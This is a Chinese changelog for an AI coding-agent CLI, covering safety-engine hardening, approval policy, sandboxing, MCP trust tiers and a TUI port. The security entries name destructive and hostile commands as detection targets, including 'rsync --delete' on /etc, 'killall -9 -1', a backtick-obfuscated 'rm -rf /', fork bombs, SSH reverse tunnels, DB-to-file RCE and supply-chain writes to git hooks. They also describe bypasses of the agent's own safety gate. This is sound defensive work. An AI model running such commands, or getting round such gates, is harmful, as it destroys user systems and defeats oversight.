- **持久化多 Agent 编排与故障恢复（B）** — `core/orchestrator.py`：`GroupState` 原子落盘（tempfile+fsync+os.replace）、任务 DAG 断点恢复、节点独立重试（指数退避）、依赖子树回滚、失败事实保留；`Orchestrator.execute/resume/state`。12 测试通过。
- **人机协同审批增强（C）** — `ui/approval_policy.py`：分层风险策略（ALLOW/ASK/DENY）、可编程规则（fnmatch/exact/prefix）、每次裁决写独立审计事件（uuid 可追溯）、动态插规则。13 测试通过。
- **UX 双栈收敛（D）** — `ui/theme.py` 主题 token 单一来源：`BRAND_PRIMARY`/`BRAND_SECONDARY` 唯一定义，`splash/mascot/kimi_modules/tui/common/tui/tui` 全部改 import token，消除游离品牌色硬编码；新增 `tests/test_theme_consistency.py` 全库 AST 扫描验证。17 测试通过。

### 测试
- 新增 57 个测试（`test_evolution_loop` 15 / `test_orchestration_persistence` 12 / `test_approval_tree` 13 / `test_theme_consistency` 17）。
- 回归：核心 193 + kernel/swarm/self-improve 59 + 渲染 90 = **342 passed**。

## [0.4.2] - 2026-11-15 (小更新 · 团组 TeamGroup + AgentCapability 能力矩阵 + 安全加固波次)

### 新增
- **团组 (TeamGroup)** — 最多 100 人纯本地团队：供应商/模型授权互通（key 所有者签名 + 时限 ≤90 天 + 无云端传 key）；`tuan team` CLI（create/show/add-member/register/issue/verify/revoke-grant/revoke-member/audit/invite/import-invite）；团组审计日志 `team_audit.jsonl`（追加链不可篡改）；跨机邀请令牌 `export_invite`/`import_invite`；web 团组面板。
- **AgentCapability 统一能力门面** — 融合各家 Agent 核心理念为可插拔能力矩阵。
- **B2/B3 安全加固波次** — 写路径硬边界 `write_boundary`（`blockWritesOutsideWorkingDirectories` + `/add-dir` 可写授权）、egress 域名白名单与网络代理、MCP `run_shell` 过 `assess_command`、背景侧门堵漏、`safe_exception_text` 控制字符剥离、hooks 扩展 / 会话事务 / 触发器 / 生命周期。
- **差距分析** — `docs/GAP-ANALYSIS-vs-ClaudeCode.md`（46 aligned / 26 gap / 9 partial / 8 N/A）。
- **可复现锁定** — `requirements.lock`（带 lock-hash 的可复现依赖锁）。

### 修复 / 治理
- `core/background_shell.py`：`stream=None` 时 `readline` 崩溃。
- `test_b2su_write_boundary`：Windows 下系统关键目录判定（`/etc` → `G:\etc` 走「目录不存在」分支漏判）。

## [0.4.1] - 2026-11-14 (小更新 · web 团队协作 + 代码动画工作台)

### 新增
- **web 团队协作页** — GitHub 设备流登录 + 协作黑板。
- **MotionHarness 代码动画节点工作台**（`/web` ComfyUI 风格）。

## [0.4.0] - 2026-11-13 (大更新 · 安全防线多路完善 + Qwen 协作 + CLI 简化)

### 概述
- **1.0 门控于 STAR**: 本版本确立 `1.0`（API 冻结）由 GitHub STAR ≥ 1000 门控；
  此前永久处于 `0.x` 磨合期迭代更新（见 VERSION_POLICY.md 顶部全局规则）。
- **API 冻结基线**: 确立 v0.4.0 公共 API 为冻结基线（`docs/API_FREEZE.md`）。

### 安全防线多路完善
- `safety_patterns.py` 拆分重组为 `patterns_data/` 包（数据逐字节一致，路径/导入不变）。
- 多路防御持续增强（神经网络学习器 + 规则引擎 + 分类器等并行判定）。

### CLI 简化
- 精简/合并命令入口，降低命令数量与操作复杂度（详见后续提交）。

### 团队协作
- 新增 Qwen 办公 2.0 团队协作模式（详见后续提交）。

### 质量
- 修复阻塞 CI 的 mypy `redundant-cast` 错误（`crypto_provider.py` / `crypto_engine.py`）。
- 修复 `arch/platform.py` 缺失 `Any` 导入导致的 `NameError`。
- 消除多处 mypy 严格模式错误（superagent / tools / cli / tui 等）。

## [0.3.4] - 2026-11-03 (小更新 · 安全引擎攻击面修复 + API 冻结)

### 安全引擎攻击面修复 (实测对抗 → 修复)
- **ReDoS 防冻结护栏** — `tuan_cli/ext/safety_redline.py`:
  11 条含嵌套 `[^\n]*` 的红线模式在 20k 字符输入上单个吃 22.5s、全量 >120s，
  攻击者可用超长载荷冻结安全闸门（ denial-of-service on the safety gate 本身）。
  双护栏：命令整体截断 `_COMMAND_MAX_LEN=2048` + 行级截断 `_MATCH_LINE_MAX=512`。
  实测 20k 输入由 >120s 降至 <1s，硬红线零漏判（危险 token 集中在行首附近）。
- **rsync --delete 目标端毁灭** — `has_rsync_delete_target()`（token 化判定）:
  `rsync --delete /x /etc` 会删空目标端系统目录，是绕过 rm 判定的攻击通道。
  归一化后 token 分类，精确定位**最后一个非旗标路径参数**作目标端 ——
  源端系统目录的良性备份 `rsync --delete /etc /b` 不误杀（正则贪婪匹配无法可靠
  区分源/目标方向，故不放正则表）。
- **信号类毁灭 (killall/pkill -9 -1)** — `tuan_cli/ext/safety_patterns.py`:
  向 PID=-1 发 KILL 等价于整机关停，补入 `_CRITICAL_PATTERNS`（旗标顺序无关）。
- **反引号命令替换 mask 回归修复** — `_mask_mentioned_literals()`:
  `rm`echo ' -rf /'``中，命令替换内的引号内容会被真实 shell 先求值再执行，
  旧 mask 逻辑把它当「提及」抹掉导致漏判。现按外层命令区分：毁灭类外层
  (rm/chmod/...) 保留原文，文本类外层 (echo/grep/...) 仍按提及抹除。
  修复 `test_command_substitution_echo_output_is_analyzed` 回归。
- **自动决策系统越级放行护栏** — `tuan_cli/tools/permissions.py`:
  `AutoModeClassifier` 自带正则远弱于安全引擎, `decide()` 原先在 auto_approve 命中时
  立即 `return allow`, 会**先于**下游 `_hardening_confirm` 越级放行硬红线/红线命令。
  实测 rsync --delete 系统目录 / killall -9 -1 / dd 直写裸盘 / chmod -R 000 /
  mkfs / fork bomb 等 9 条全部可被 Auto 模式越级放行。现 auto_approve 放行前用
  `ext.safety_engine.is_redline` 兜底 fail-closed（引擎不可用时降级为需确认）,
  确保自动决策严格服从安全引擎 —— 这是「倒数第二道防线不可越级放行」语义的落实。
- **第 19 轮对抗修复** — 绕过矩阵实测发现 4 处误杀 + 21 处漏判:
  - 误杀修复: `cat /etc/crontab`/`cp /etc/crontab`（读取 crontab 文件）收紧 crontab 规则
    为命令词首判定；`tar czf - ./docs | ssh backup 'cat > b.tar.gz'`（良性备份）收紧
    tar|ssh 规则仅在含敏感路径/打包 `.`/`*` 时判 high；`nmap -p 80 example.com`
    （显式单端口扫描具体域名）在 critical 层补 `-p` 豁免。
  - 漏判修复: 补 SSH 反向/动态隧道（`ssh -R/-D`/`autossh`）、DB 写文件 RCE
    （`INTO OUTFILE`/`COPY TO`/`redis CONFIG SET dir`/`mongosh db.eval`）、进程注入
    （`gdb -p call system`/`strace inject`/`LD_LIBRARY_PATH`/`PYTHONPATH`/`ptrace`）、
    MITM 工具（`ettercap`/`arpspoof`/`mitmproxy`/`tcpdump`）、内核控制写、
    供应链投毒（写 `.git/hooks/`/`.pre-commit-config.yaml`/`.github/workflows/`）。
  - 全量回归 54 passed（含 rounds 6–16 + auto_mode + doc_numbers）。
- 全量安全测试套件 **179 passed**（20 个 safety test 文件，本轮复测）。

### API 冻结 (v0.3.4 起)
- 公共 API 面（`tuan_cli/__init__.py` 导出、CLI 命令名、`ext/safety_*` 判定函数签名、
  `core/kernel.py` 插件协议）进入冻结期：破坏性改动需走 deprecation window（≥1 小版本）。
- 详见 `docs/API_FREEZE.md`。
- 版本号 0.3.3 → 0.3.4（`tuan_cli/version.py` 单一源 + `pyproject.toml`）。

### 清理 (codebase hygiene)
- **探针/陈旧脚本移出根目录**: 未跟踪的遗留探针 `push_api.py` / `push_api.ps1`
  与指向已删除 `SoulTests/` 目录的陈旧死脚本 `run_soul_tests.ps1` 集中到
  `scripts/debug/`（`run_soul_tests.ps1` 走 `git mv` 保留历史）。根目录仅保留
  合法入口脚本 `install.ps1`。
- **术语全面修正**: 架构文档 (中/英)、CHANGELOG、CONTRIBUTING、README 全语言、
  `docs/ecosystem_bridge.md`、`docs/QUICKSTART.md`、`docs/GAP-ANALYSIS-vs-ClaudeCode.md`
  及源码注释 (`core/kernel.py`、`core/agent.py`、`core/subagents.py`、`core/prompts.py`、
  `core/boundary_auto.py`、`core/security_plugin.py`、`core/collaboration_plugin.py`、
  `core/goal_mode.py`、`kernel_patch/*`、`cli/cmd_doctor.py`、`cli/cmd_onboarding.py`、
  `tools/subagent_tool.py`、`__init__.py`) 中的「微内核 / microkernel」统一改称
  「插件容器 / plugin container」，并在 `ARCHITECTURE*.md`、`core/kernel.py` 补充
  术语说明（经典 microkernel 指 OS 服务下移用户态，本容器保留服务注册表+事件总线，
  并非最小化内核）。

### 1.0 目标升级
- **平台矩阵**: Linux 6.5+ / Windows 10+ / macOS 17+ 三平台「最安全」。
- **安全栈分层**: 所有命令完全不绕过 → 自动决策系统 (倒数第二道防线，完全本地、
  极低占用，纯 Python 无外部模型依赖) → 硬红线 (最后一道，永不自动执行)。
- **术语修正**: "微内核" 仅指 `core/kernel.py` 的插件容器实现（准确），
  不再泛指整个产品架构 —— 整体是「插件化宿主 + 分层安全栈」。

## [Unreleased] - 安全加固持续迭代

### E2 信任自动衰减：主链路接线 + fail-closed（2026-11-06）
- **接线**：`core/workspace_trust.py::check_trust()` 现在自动执行衰减校验。此前
  `check_for_decay()` / `apply_decay()` 只有单元测试调用，`cli/cmd_chat.py` 与
  `web/server.py::trust_status` 都直接读 `record.level`，衰减从未在运行时生效；
  `get_project_info()` 也改为走 `check_trust()`，消除 CLI 已降级而 Web 仍显示 trusted 的口径分裂。
- **指纹基线**：确认 trusted 时持久化「顶层目录结构 + 敏感文件 (`.env` / 密钥 /
  `.git/config` / `*.pem` 等) 的路径、大小、mtime_ns」SHA-256；任一变化即降为 limited
  并要求重新确认。扫描限深 4 层、限 20000 条目、跳过依赖/构建目录、不读文件内容。
- **fail-closed**：扫描失败（目录消失 / 权限错误 / 条目超限）不再 `except: pass` 返回「无变化」，
  而是降级为 limited；老版本无指纹记录只补建基线，避免每次启动误报。
- **活跃时间**：`last_used` 由 `check_trust()` 自动维护（60 秒节流落盘），修掉活跃工作区
  30 天后被误判「长期未使用」的问题；降级原因与时间写入记录并暴露给 UI / Web。
- `cli/cmd_chat.py` 在衰减发生时给出可见提示（有 warning/info 接口时）。

### E5 写风暴检测：滑动窗口一致性修复
- `core/tool_executor.py::_WriteStormDetector` 的「不同文件数」原按整个会话累计，
  一旦改过 15 个文件就永久告警且 `reset()` 前不可恢复。现在文件维度与次数维度共用
  60 秒窗口，告警态随窗口过期复位。
- 修正告警文案把「写操作次数」误写成「秒数」的问题。

### E6 权限规则：负向排除 + MCP 工具名（部分落地）
- `tools/permissions.py::match_rule()` 支持 `exclude: "glob"` 与 `pattern: "!glob"`：
  目标命中排除模式时该规则不生效，用于给宽泛 allow 开洞（如允许 `git *` 但排除
  `git push --force*`），避免「永远允许」变成持久提权入口。
- **deny 规则忽略 exclude**（fail-closed，拒绝规则不允许被放宽）；优先级仍 deny > ask > allow。
- MCP 调用按 `mcp__<server>__<tool>` 规范化参与 tool 匹配，可对单台不可信 server 精确拒绝。
- `inspect()` 同步支持排除语义；会话内临时授权提升仍为待办（依赖交互设计）。

### E8 安全配置强校验 + 可观测性
- 新增 `config/security_schema.py`：`sandbox` / `permissions` 的强校验。此前
  `config/validate.py` 只校验模型 / agent / context 数值，安全段写错一个键会**静默失效**
  （非 dict 规则被跳过、未知 action 被跳过、`sandbox.enabled=false` 短路四层滤网）。
- 接入 `config/validate.py`（`tuan config validate`）与 `cli/cmd_harden.py`（`tuan harden status`
  新增「安全配置 schema」段）；缺失字段不报错，只报显式写错 / 显式关闭关键防线。

### R8 异常即放行修复
- `PermissionPolicy._hardening_confirm()` 在红线引擎导入失败时 `except: pass` 后继续
  YOLO 自动批准，导致超长命令 / FD 重定向 / PowerShell IEX / Docker 守护进程重定向
  在引擎不可用时被静默放行。现改为返回 `confirm` 并标注 fail-closed。

### E3 Job Object 资源配额落地 + 降级不再误报（2026-11-06）
- **核心修复**：`SandboxManager._run_syscall()` 旧实现把 `enforced=True` 写死，
  platform 层内部退化为普通子进程（libseccomp 缺失 / Job Object 不可用）时，
  上层仍认为「已 OS 级强隔离执行」并放行。现在 `SyscallResult` 带
  `enforced` / `degraded_reason` / `error`，所有 fallback 显式 `enforced=False`。
- `arch/platform.py`：新增 `JobObjectLimits` 纯数据层；`_set_job_limits()` 两次
  `SetInformationJobObject`（class 9 内存/workingset/进程数 + class 15 CPU 硬上限，
  `ENABLE|HARD_CAP`）。旧实现 `cpu_rate_pct` 完全没用，`MaximumWorkingSetSize` 缺
  `JOB_OBJECT_LIMIT_WORKINGSET` flag 不生效。
- **fail-closed**：`AssignProcessToJobObject` 失败不再 `pass` 照跑，杀掉子进程并返回
  `blocked=True / enforced=False`；配额任一步失败即抛错。
- 进程树击杀三级兜底：`TerminateJobObject` → `taskkill /T /F` → `proc.kill()`。
- `sandbox/backends.py::_jobobject_available()` 改为真实 `CreateJobObjectW` +
  `QueryInformationJobObject` 能力探测，不再「win32 就算可用」。
- 新配置键 `sandbox.resource.cpu_rate_pct / active_process_limit /
  kill_timeout_seconds`，纳入 E8 强校验。
- **边界**：Job Object 仅 Windows 生效；本环境为 Linux，Windows 路径由 fake kernel32 /
  fake Popen 单测覆盖，**未在真实 Windows 主机验证**。Linux/macOS 仍须外部容器或 VM。

### E4 审计关联合并 + 跨会话异常检测（部分落地）
- 新增 `core/audit_correlation.py`：`burst`（窗口内同源重复）、`cross_session`
  （同一指纹出现在 ≥2 会话，抓跨会话投毒/提示注入复用）、`severity_escalation`
  三类聚合告警。指纹不含 session/seq/ts，归一化掉路径与数字；内存有上界。
- **纯观测**：不改 `AuditRecord`、不参与裁决、异常全吞；告警只推送到**已存在**的
  全局事件总线（不主动创建以免副作用）。
- `SecurityAuditor` 启动时从 AEAD 日志 `replay()` 历史，跨会话检测可跨越进程重启；
  `recent_alerts()` / `correlation_stats()` / `stats()["correlation"]` 可查。
- `harden/audit_export.py`：按大小轮转（`max_bytes` / `backup_count`）、0600 权限，
  `export_file()` 批量重放同样生效。**导出加密仍为待办**（需独立密钥管理方案）。
- 顺手修复：无控制终端下 `os.getlogin()` 抛 OSError 导致审计器初始化崩溃；
  指纹格式保持不变，既有加密日志仍可解密。

### E1 MCP server 信任分级（2026-11-06）
- 新增 `tools/mcp/policy.py`：持久化每台 server 的权限域（`tier` / `read_only` /
  `tool_allowlist` / `tool_denylist` / `allowed_domains` / `max_calls_per_session` /
  `require_confirm`），原子写入 `~/.tuan/mcp_server_policy.json`（0600）。
- **默认 untrusted**：未登记 server 一律拒绝，必须显式 `grant()`；`trusted` 档强制要求
  显式白名单，拒绝「无白名单 = 全放行」。deny 优先、域名白名单（含嵌套 URL）、会话配额、
  **会话内可回撤**（`revoke_session()` 即刻生效）。
- **损坏即拒绝**：策略文件损坏 / 版本不符时进入 `locked` 拒绝所有调用，**不重建为空策略**。
- **接线**：`build_permission_policy()` 注入全局 store，主链路 `mcp_call` 真的经过信任分级；
  策略层初始化失败注入 `_DenyAllMCPPolicy`，不再 `pass` 回退到裸路径。
  新键 `mcp.policy.enabled`（缺省启用）纳入 E8 强校验。
- **TUI 卡片已落地**：`request_grant()` 经 `ui/approval_overlay.py` 呈现完整权限域并
  路由显式决策；「仅本会话」用内存临时策略不写盘，「持久化」才调 `grant()`；
  拒绝 / 中止 / 通道异常一律不改策略。

### E7 副本 diff 可视化确认（2026-11-06）
- **发现 1**：`copy_diff_apply` 是纯文档特性 —— L2 写入 `verdict.workspace_mode` 并进审计
  context，但 `execute_isolated()` 从未读取，`isolate_workdir`/`diff`/`apply` 生产代码零调用点，
  高危命令实际仍在真实工作区裸跑。现按 `workspace_mode` 分派，真的在副本里执行并确认后写回。
- **发现 2**：`Snapshot.capture()` 跳过所有点目录，副本里改 `.github/workflows/ci.yml` 时
  `diff()` 返回空，确认界面显示「无变更」。实测复现后改为只跳过 `_IGNORED` 与隔离副本自身。
- 新增 `DiffPreview` / `DiffEntry`：内容前 20 行预览、二进制标注、`.env`/私钥/credentials
  `[!敏感]` 高亮、`to_text()` 纯文本渲染；`confirm_apply()` fail-closed（无确认通道 / 异常 /
  拒绝均不写回）+ **TOCTOU 指纹复检**，不引入快照缓存。
- `SandboxExecResult` 增加 `workspace_mode` / `applied` / `applied_files` / `diff_preview` /
  `confirm_reason`；拒绝时预览一并放进 `error`；副本在 `finally` 必定清理。
- **边界（后续修订）**：TUI 审批卡片与 headless 默认通道已补齐（见下方 TUI 条目），
  `confirm_apply()` 的 fail-closed 与 TOCTOU 复检未放宽；与 Windows Job Object
  叠加未做真机验证（同 E3）。

### TUI 审批外壳：借鉴 Codex CLI 交互契约（2026-11-06）
- 按需求把 `openai/codex` 的 TUI 源码**完整下载到本地核查**：
  `codex-rs/tui/` 为 Rust + ratatui + crossterm + tokio，**165 个顶层模块、1216 个
  `.rs` 文件、492414 行**（另跳过 1491 个快照文件）。
  `LICENSE` 与 `NOTICE` 原文**完整照抄**到 `THIRD_PARTY_LICENSES/`（Apache-2.0 第 4 条 +
  上游 NOTICE 归属要求，其中还含 Ratatui 的 MIT 声明）。
- **未逐字复制 Rust 源码，也不宣称复制了**：跨语言无可执行语义；且整体替换 TUI 外壳会
  把权限策略注入 / `ctx.confirm` / 沙箱路由这些挂在现有入口上的接线全部甩掉，等于重新
  打开 E1–E8 修好的侧门。改为**等价移植交互外壳并内联**到 `tuan_cli/ui/approval_overlay.py`：
  `ApprovalRequest` → 选项列表 → 显式决策事件 → 路由，卡片排版沿用现有
  `_render_confirm_card` / `_render_ask_card` 盒子渲染器，不引入 ratatui。
- 借鉴并落地的四条契约（来自 `bottom_pane/approval_overlay.rs`）：
  ① 选择总是发出显式决策事件（无「没输入 = 同意」）；
  ② Esc / 取消永远映射 Abort，ABORT 优先于确认码校验（上游对 MCP elicitation 特别保证
  "关闭对话框不会静默变成 continue without info"）；
  ③ UI 层不判定安全性，只呈现选项并路由决策（上游原文注释）；
  ④ `Accept` / `AcceptForSession` 作用域区分 → `ONCE` / `SESSION`。
- 相对上游的修改：Python dataclass 请求模型；决策解析 fail-closed（未知输入 RETRY、
  错码 DENY、非 TTY headless 用 6 位精确确认码、stdin 不可用 ABORT）；新增 E1 信任授予
  与 E7 DiffPreview 两类卡片（上游无对应物）。
- **E1 接线**：`request_grant()` 呈现 tier / allowlist / denylist / domains 全量权限域；
  ONCE 用内存临时策略携带完整权限域（不写盘，避免"未登记 server + 会话授权 = 隐式全放行"），
  SESSION 才 `grant()` 持久化；拒绝 / 中止 / 通道异常不改策略。
- **E7 接线**：`confirm_apply()` 新增 `card_renderer`，manager 统一走 `make_confirm_callable()`；
  有 `ctx.confirm` 时把结构化卡片交给现有 TUI 挂起式确认通道（卡片不显示确认码提示，
  与 y/n 通道一致，杜绝"写着要输码、按 y 就放行"）；无通道时提供 headless 默认通道
  （打印卡片 + 精确确认码 + stdin，非 TTY / EOF 即 ABORT）。
  **行为变更**：上一轮「无 confirm 通道直接失败」的 headless 缺口已补上，但 fail-closed
  未放宽 —— 只是给了一个同样要求显式决策的通道。
- 归属：`NOTICE` 新增第 9 条（Apache-2.0、OpenAI 版权、Ratatui MIT、非源码移植说明、
  "OpenAI 不背书"），`SECURITY.md` / `SECURITY_EN.md` 新增「TUI 外壳借鉴说明」并更新
  E1/E7 路线图状态与边界口径。
- **边界（如实）**：TUI 复用现有 `confirm()` 文本框通道，**没有**把 prompt_toolkit 应用
  换成 ratatui 式 Widget/Buffer 架构；E1 的持久化授权作用域比 Codex 的 session 更宽，
  已在卡片上明示「跨重启生效」。

### TUI 对齐层：向「与 Codex 完全相同但有本地化」推进（2026-11-06，第 10 轮）
- **口径更正**：上一轮把上游 TUI 写成「567 个 `.rs` / 约 24.7 万行」，来自一次
  不完整的 sparse 解压（1135 个文件）。从 tarball **完整提取**后真实规模是
  **165 个顶层模块 / 1216 个 `.rs` / 492414 行**（另跳过 1491 个快照文件）。
  `NOTICE` 第 9/10 条、`SECURITY.md`、`SECURITY_EN.md`、本文件全部修正，
  `TUI_PARITY.md` §2 记录更正过程。低估不当事实用。
- 新增 `tuan_cli/tui/parity/`（纯 Python，零 Rust 源码）：
  - `upstream_spec.py`：165 模块树（逐字取自 `lib.rs` 的 `mod` 声明）+ 功能域分组、
    布局常量（`LIVE_PREFIX_COLS=2` / `MAX_POPUP_ROWS=8` /
    `MIN_LIST_WIDTH_FOR_SIDE=40` / `SIDE_CONTENT_GAP=2` /
    `MENU_SURFACE_HORIZONTAL_INSET=4` / `MAX_KEY_CHORD_STROKES=2`）、
    键位规格规范化（修饰键恒按 `ctrl-alt-shift-super-<key>` 排序，
    `escape→esc` / `pageup→page-up` 等别名，和弦最多 2 击，`leader <key>`）。
  - `keymap.py`：Codex `keymap.rs::built_in_defaults()` 的默认键位表
    （8 context / 82 动作 / 74 已绑定）+ `RuntimeKeymap`，对齐上游四条职责：
    context→global→defaults 优先级、显式解绑（`[]`/`null` 不等于「未配置」）、
    唯一性冲突检测、保留键 `ctrl-c`（`fixed.interrupt_or_quit`）不可重绑，
    错误带 `tui.keymap.<ctx>.<action>` 路径。
  - `i18n.py`：17 条 Codex 英文原文 → 10 语言本地化（en / zh-CN 全量），
    接项目现有 i18n 回退链，永不抛异常、永不返回空串。
  - `matrix.py`：165 模块逐条状态（aligned / localized / not_applicable /
    pending）、覆盖率、差距队列、自检。
- **审批键位对齐到 Codex 原生**：`y` 批准 / `a` 本会话 / `p` 前缀 / `d` 拒绝 /
  `n` 拒绝并说明 / `c` 中止；新增 `PREFIX`、`DECLINE` 决策与对应 scope。
  上一轮 `s` / `1` / `2` 等保留为本地化兼容别名。`Esc` 仍是 `ABORT`
  （比上游 exec 模式 decline 更严格，`TUI_PARITY.md` §6 如实标注）。
  卡片选项标签与提示行改走 `pt()`，中文呈现但键位与 Codex 一致。
- 新增 `tuan tui parity` / `--gaps` / `--report-json`（避开主解析器
  `--json-schema*` 前缀歧义），把对齐态势变成可观测命令。
- 新增 `TUI_PARITY.md`：定义「完全相同」的五个可核验维度、分组矩阵、
  **当前指标不虚报**（aligned 14 / localized 57 / n/a 63 / **pending 31**；
  宽口径 81.2%、严格 43.0%、**逐值对齐仅 8.5%**、`fully_identical=false`）、
  第 11–15 轮清零路线、本地化清单、合规声明。
- 归属：`NOTICE` 第 10 条（组件树/键位/常量属事实性内容，文案为重新本地化，
  列出全部修改点，"OpenAI 不背书"），许可全文仍在 `THIRD_PARTY_LICENSES/`。
  **仍未逐字复制任何 Rust 源码**，也未替换 prompt_toolkit 应用骨架与安全接线。
- **边界（如实）**：还没到「完全相同」——31 个模块待对齐；`localized` 表示
  功能域等价 + 本地化实现，不是逐模块代码对齐；`not_applicable`（63）是
  OpenAI 专属能力，不计入成果。逐值对齐 8.5% 是真实工作量。

### 输入/终端能力对齐层：input_keymap 组清零（2026-11-06，第 11 轮）
- 新增 `tuan_cli/tui/inputkit/`（纯 Python，**零 Rust 源码逐字复制**），
  7 个模块逐一对齐 `codex-rs/tui/src/` 的 `input_keymap` 组：
  - `vim_search.py`：字面匹配（非正则）、范围覆盖完整 grapheme、
    `Forward/Backward` + `reversed()`、空查询无匹配。grapheme 分段用
    stdlib `unicodedata` 的 **UAX #29 近似实现**，如实标注不声称与
    Rust `unicode-segmentation` 逐字节一致。
  - `activation_key_guard.py`：`INITIAL_GUARD=1s` /
    `LEGACY_REPEAT_GUARD=1s`，Press/Repeat/Release 六分支状态机，
    物理键比较忽略 shift/大小写；`Instant` → 可注入 `time.monotonic()`。
  - `copy_input_guard.py`：Rust `Drop` → 上下文管理器，
    `TranscriptCopyClosed` 释放；**异常路径也必须释放**（否则排队提交
    永久暂停），幂等，发送器失败仍标记已释放且不吞用户异常。
  - `custom_terminal.py`：双缓冲 `diff_buffers` 的行尾单条
    `ClearToEnd` 优化、`AlwaysUpdate` 空白不被尾部过滤、宽字符跨界
    强制清除、`Skip` 语义、BSU/ESU 同步帧、Drop 恢复光标样式与光标。
    上游明确标注派生自 `ratatui::Terminal`、采用 **MIT**，已在 `NOTICE`
    第 11 条与 `TUI_PARITY.md` §8 记录双重归属。kitty/sixel 图片协议
    不实现（`not_applicable`），字段保留为空，不谎称支持。
  - `terminal_program_status.py`：`MIN_VTE_VERSION_WITH_SAFE_OSC=5400`、
    OSC 7501/21337、`Idle/Working/Waiting` 与
    `#00d75f/#ff9500/#5f87ff`、锁内原子去重缓存、`invalidate()`、
    `;`/`\` 转义防 OSC 注入。
  - `terminal_hyperlinks.py`：**本轮安全价值最高**。
    `MAX_HYPERLINK_DESTINATION_BYTES=8192`、**17 项**工作区扩展名
    白名单、`canonicalize`+`strip_prefix` 逃逸校验、symlink/隐藏目录
    拒绝、普通文件与扩展名一致性、图片魔数探测（防 `screenshot.png`
    其实是脚本）、OSC 8 字节不参与折行与宽度计算。
  - `terminal_visualization_instructions.py`：feature gate、非空拼接、
    四条约束（表格/树/时间线/**ASCII-only**）；中文常量为默认，
    英文原文保留供核销。
- **安全增强（比上游更严格，不是放宽）**：`web()` 增加 http/https
  scheme 白名单 + OSC/BEL 控制字符拦截 + 超长降级为纯文本（上游
  `web()` 不校验目的地）；终端状态默认 **no-op writer**，未显式
  `configure(writer=...)` 绝不写任何转义序列；detail 先剥离控制字符
  并限长再转义；工作区文件校验对 symlink 祖先 fail-closed。
- `tuan_cli/tui/parity/matrix.py`：7 个模块从 `pending` 转 `aligned`
  （每条都有实现与测试落点）。`parity_report()` / `parity_validate()`
  接入 `inputkit` 自检；`tuan tui parity` 增加输入层摘要行。
- **指标如实更新**：aligned 14→**21**、pending 31→**24**、
  宽口径 81.2%→**85.5%**、严格 43.0%→**47.3%**、逐值对齐
  8.5%→**12.7%**；`fully_identical` 仍为 `false`。
  `TUI_PARITY.md` 的分组表、aligned 表、指标块、待办队列、第 11–15 轮
  路线（第 11 轮标 ✅）、本地化清单、§8 合规声明全部同步。
- 文档：`NOTICE` 第 11 条（含 ratatui MIT 归属与全部本地化修改点）、
  `SECURITY.md` / `SECURITY_EN.md` 第 11 轮小节、
  `SECURITY_BASELINE.md` R22、`TUI_PARITY.md`。
- **边界（如实）**：`input_keymap` 组已清零，但**整体还不是
  「完全相同」**（还剩 24 个）；grapheme 是近似实现；`custom_terminal`
  的图片协议未实现；状态发射默认关闭，需显式启用；本轮未改任何
  键位、布局数值或安全接线。

### 应用核心对齐层：core_app 组清零（2026-11-07，第 12 轮）
- 新增 `tuan_cli/tui/corekit/`（纯 Python，**零 Rust 源码逐字复制**），
  9 个模块逐一对齐 `codex-rs/tui/src/` 的 `core_app` 组：
  - `app.py`：`THREAD_EVENT_CHANNEL_CAPACITY=32768`、
    `EXTERNAL_EDITOR_HINT` 原文、`AppRunControl` / `ExitReason` /
    `AppExitInfo::fatal` 清空其余字段、`rollout_path_is_resumable`
    （存在 + 普通文件 + len>0）。**`assert_wiring_intact()` 真实 import
    验证 6 条既有安全接线**（见下）。
  - `app_backtrack.py`：六步 Esc/Enter 状态机（prime → 浏览 → 左右选
    → Ctrl+T 详情 → Esc 恢复 → Enter revert）、`base_id` 变更强制作废
    旧选择、`usize::MAX` → `NO_SELECTION` 哨兵、两条提示常量中英双份。
  - `app_command.py`：**本轮安全价值最高**。`RealtimeOfferSdp` /
    `RealtimeSpeechText` 的 Debug 与 Serialize 恒为 `<redacted>`，
    ICE 凭据与语音文本不进诊断/会话录制，明文只在信令边界还原。
    本地化更严：`repr` / `str` / f-string / `to_dict` / `==` 全脱敏，
    `reveal()` 是唯一出口且带调用计数。`UserVerificationResponse.proof`
    对齐 `serde(skip_serializing)`，`to_dict()` 绝不含明文。
  - `app_event.py`：类型化事件、`CodexOp` **不双记** inbound 日志、
    `ExitMode` 三态（Immediate 明确会丢在途工作）、`FeedbackCategory`
    / `RunningTaskExitAction` / `SideStartMode`；新增
    `validate_thread_op()` 拒绝空 thread_id。
  - `app_event_sender.py`：**voice_only 白名单先判定再记日志**（被丢弃
    事件不进日志）、Ops 不双记、发送失败吞错并记 error、10 个便捷
    方法。tokio 无畏通道 → 可注入 sink + **有界队列**（满则拒绝计数）。
  - `app_info.py`：wire→domain **显式转换函数**（对齐 Rust 孤儿规则，
    不用 `From`），15 / 6 / 11 / 1 / 3 字段逐项解构；动态 Python 无
    编译期类型保护，故加**严格字段白名单** + http/https URL 校验，
    未知服务端字段绝不泄漏进领域对象 / UI / 日志。
  - `chatwidget.py`：committed cells + 原地可变的 active cell、
    缓存键变化才重建 live tail（时间依赖输出强制刷新）、
    **`agent_turn_running` 与 `mcp_startup_status` 两个独立生命周期
    派生单一 busy 指示器**（防 MCP 启动期间误报空闲导致重复提交）。
  - `cli.py`：公开 flag 与 `#[clap(skip)]` 内部参数分离；
    **`mark_tui_args` 两条冲突规则 fail-closed** ——
    `dangerously_bypass_approvals_and_sandbox`（本地名 `--yolo`）与
    `approval_policy`、`auto_review` 与 `approval_policy` 互斥；两个
    绕过开关叠加也拒绝。返回结构化问题 + `is_safe_to_start()` 拒绝启动。
  - `resize_reflow_cap.py`：`1000 / 9001 / 3500 / 10000` 四档、
    Auto/Disabled/Limit 三态（`None` = 显式禁用保留全部行）、
    **VS Code 环境探测优先于终端名**；非法 `Limit` fail-closed 回退
    保守 fallback。
- **既有安全接线保护（用户明确要求，本轮硬约束）**：
  `app.assert_wiring_intact()` 真实 import 现有模块，逐项验证
  `build_permission_policy` 注入、`_DenyAllMCPPolicy` 返回 deny、
  `ctx.confirm` 通道、`make_confirm_callable` 卡片接线、
  `confirm_apply` 副本确认、`ABORT` 显式决策（无输入 / Esc 绝不变成
  同意）共 **6 项**，接入 `corekit_validate()` / `parity_validate()` /
  回归集。**本轮没有替换任何现有运行时对象**，前 11 轮修好的侧门
  一个都没重开。
- `tuan_cli/tui/parity/matrix.py`：9 个模块从 `pending` 转 `aligned`
  （每条都有实现与测试落点）。`parity_report()` / `parity_validate()`
  接入 `corekit` 自检；`tuan tui parity` 新增「应用核心」「安全接线」两行。
